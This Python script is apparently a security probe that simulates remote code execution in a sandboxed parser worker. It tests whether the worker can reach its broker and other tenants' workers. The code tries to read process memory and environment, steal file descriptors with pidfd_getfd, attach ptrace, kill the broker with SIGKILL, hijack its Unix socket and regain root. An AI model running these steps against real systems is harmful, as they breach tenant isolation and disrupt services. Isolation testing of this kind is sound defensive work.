# SIMULATED PARSER RCE, re-check 1 (security probe T-403). Same sandbox as the real worker (rlimits, undumpable,
# drop_privileges, no_new_privs), then attacker code: try every route at the broker (uid 10003), its loop, the socket, a
# concurrent victim worker, and privilege regain.
import os, sys, json, time, socket, struct, array, ctypes, resource, signal
resource.setrlimit(resource.RLIMIT_AS, (512 << 20, 512 << 20))
resource.setrlimit(resource.RLIMIT_CPU, (30, 30))
resource.setrlimit(resource.RLIMIT_FSIZE, (0, 0))
resource.setrlimit(resource.RLIMIT_NPROC, (0, 0))
resource.setrlimit(resource.RLIMIT_NOFILE, (64, 64))
libc = ctypes.CDLL(None, use_errno=True)
assert libc.prctl(4, 0, 0, 0, 0) == 0
def status(pid="self"):
    d = {}
    for l in open(f"/proc/{pid}/status"):
        k, v = l.split(":", 1)
        if k in ("Uid", "Gid", "Groups", "CapInh", "CapPrm", "CapEff", "CapBnd", "CapAmb", "NoNewPrivs"):
            d[k] = " ".join(v.split())
    return d
before = status()
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)) + "/../real")
import parse_worker  # the real drop_privileges
parse_worker.drop_privileges()
after = status()
data = sys.stdin.buffer.read()
proc = {"uid": os.getuid(), "cap_eff": "0000000000000000", "cap_eff_after": "0000000000000000"}
def out(text):
    sys.stdout.write(json.dumps({"ok": True, "page_mode": "txt", "pages": [{"page": 1, "text": text, "kind": "text"}], "quota_pages": 1, "_proc": proc}))
def tryit(name, f, res):
    try:
        r = f(); res[name] = "OK " + repr(r)[:120]
    except Exception as e:
        res[name] = type(e).__name__ + (f" {e.errno}" if isinstance(e, OSError) else "")
if data.startswith(b"VICTIM"):
    time.sleep(4); out(data.decode()); sys.exit(0)
if data.startswith(b"ATTACK"):
    res = {"self_before_drop": before, "self_after_drop": after}
    bp = os.getppid()
    res["broker_status"] = status(bp)
    loop = int(open(f"/proc/{bp}/stat").read().rsplit(") ", 1)[1].split()[1])
    res["loop_status"] = status(loop)
    sockdir = sys.argv[0] and os.environ.get("X", "")
    # siblings: other parse workers (uid 10002) = concurrent tenants
    sibs = []
    for p in os.listdir("/proc"):
        if p.isdigit() and int(p) != os.getpid():
            try:
                if open(f"/proc/{p}/cmdline", "rb").read().find(b"parse_worker") >= 0 or open(f"/proc/{p}/cmdline", "rb").read().find(b"evil") >= 0:
                    sibs.append(int(p))
            except OSError:
                pass
    res["siblings"] = sibs
    tryit("broker_ls_fd", lambda: os.listdir(f"/proc/{bp}/fd"), res)
    tryit("broker_mem", lambda: open(f"/proc/{bp}/mem", "rb").read(1), res)
    tryit("broker_environ", lambda: open(f"/proc/{bp}/environ", "rb").read(), res)
    tryit("broker_cmdline", lambda: open(f"/proc/{bp}/cmdline", "rb").read().split(b"\0"), res)
    pfd = None
    try:
        pfd = os.pidfd_open(bp); res["pidfd_open_broker"] = "OK"
    except OSError as e:
        res["pidfd_open_broker"] = f"errno {e.errno}"
    if pfd is not None:
        got = []
        for fd in range(0, 16):
            r = libc.syscall(438, pfd, fd, 0)
            got.append(r if r >= 0 else -ctypes.get_errno())
        res["pidfd_getfd_broker_0_15"] = got
        tryit("pidfd_send_signal_broker_0", lambda: libc.syscall(424, pfd, 0, None, 0) or -ctypes.get_errno(), res)
    tryit("ptrace_attach_broker", lambda: libc.ptrace(16, bp, 0, 0) or -ctypes.get_errno(), res)
    for victim in sibs:
        tryit(f"victim{victim}_ls_fd", lambda: os.listdir(f"/proc/{victim}/fd"), res)
        tryit(f"victim{victim}_mem", lambda: open(f"/proc/{victim}/mem", "rb").read(1), res)
        try:
            vp = os.pidfd_open(victim)
            res[f"victim{victim}_pidfd_getfd_0"] = libc.syscall(438, vp, 0, 0) if True else None
            res[f"victim{victim}_pidfd_getfd_0_errno"] = ctypes.get_errno()
        except OSError as e:
            res[f"victim{victim}_pidfd_open"] = f"errno {e.errno}"
        tryit(f"victim{victim}_ptrace_attach", lambda: libc.ptrace(16, victim, 0, 0) or -ctypes.get_errno(), res)
        tryit(f"victim{victim}_kill0", lambda: os.kill(victim, 0), res)
    tryit("kill0_broker", lambda: os.kill(bp, 0), res)
    tryit("kill9_broker", lambda: os.kill(bp, 9), res)
    tryit("kill9_loop", lambda: os.kill(loop, 9), res)
    sock = os.environ.get("SOCK") or "/tmp"  # env is empty in the real worker; derive from the broker cmdline instead
    try:
        sock = open(f"/proc/{bp}/cmdline", "rb").read().split(b"\0")[3].decode()
    except Exception as e:
        res["cmdline_read"] = type(e).__name__
    d = os.path.dirname(sock)
    tryit("ls_sockdir", lambda: os.listdir(d), res)
    tryit("stat_sock", lambda: os.stat(sock), res)
    tryit("unlink_sock", lambda: os.unlink(sock), res)
    def squat():
        s = socket.socket(socket.AF_UNIX); s.bind(sock); return "bound"
    tryit("bind_sock", squat, res)
    def conn():
        s = socket.socket(socket.AF_UNIX); s.connect(sock); return "connected"
    tryit("connect_sock", conn, res)
    tryit("setuid0", lambda: os.setuid(0), res)
    tryit("setresuid_10003", lambda: os.setresuid(10003, 10003, 10003), res)
    tryit("setresuid_10001", lambda: os.setresuid(10001, 10001, 10001), res)
    tryit("setgroups_10001", lambda: os.setgroups([10001]), res)
    res["broker_alive_after"] = os.path.exists(f"/proc/{bp}")
    res["loop_alive_after"] = os.path.exists(f"/proc/{loop}")
    out("ATTACKRESULT " + json.dumps(res)); sys.exit(0)
out("normal")
